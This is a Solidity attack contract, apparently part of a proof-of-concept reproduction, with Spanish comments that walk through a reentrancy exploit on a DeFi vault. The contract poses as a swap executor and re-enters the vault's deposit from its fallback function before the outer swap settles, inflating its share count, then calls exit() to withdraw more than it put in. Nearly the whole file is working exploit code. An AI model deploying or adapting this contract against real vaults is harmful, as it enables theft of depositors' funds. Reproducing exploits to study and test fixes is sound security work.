// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {IVault} from "../utils/IVault.sol";

/// El atacante se pone a sí mismo como ejecutor del swap. Como en el PoC real, no hace falta
/// definir `callBytes`: la llamada del router cae en `fallback()`. Desde ahí vuelve a entrar a
/// `deposit` ANTES de devolver el resultado del swap de afuera.
contract MaliciousExecutor {
    IVault public immutable vault; // el vulnerable o el fixed, da igual: misma ABI
    uint256 private innerAmount;
    bool private reentered; // vuelve a entrar una sola vez (en el PoC real: `nonce % 2`)

    constructor(IVault _vault) payable {
        vault = _vault;
    }

    function attack(uint256 outerAmount, uint256 _innerAmount) external {
        innerAmount = _innerAmount;
        vault.deposit{value: outerAmount}(address(this)); // depósito de afuera
        vault.exit(); // cobra con las shares de más
    }

    /// El router llama a `callBytes(...)` con los fondos del swap. Acá no existe: cae en el fallback.
    fallback() external payable {
        if (!reentered) {
            reentered = true;
            vault.deposit{value: innerAmount}(address(this)); // depósito de adentro
        }
        // Devuelve el resultado del swap (1:1) al router. En el de afuera, recién ahora:
        // cuando el vault lea `totalSupply`, ya va a incluir las shares del de adentro.
        (bool ok,) = msg.sender.call{value: msg.value}("");
        require(ok);
    }

    /// Para cobrar lo que paga `exit()` (ETH sin calldata).
    receive() external payable {}
}
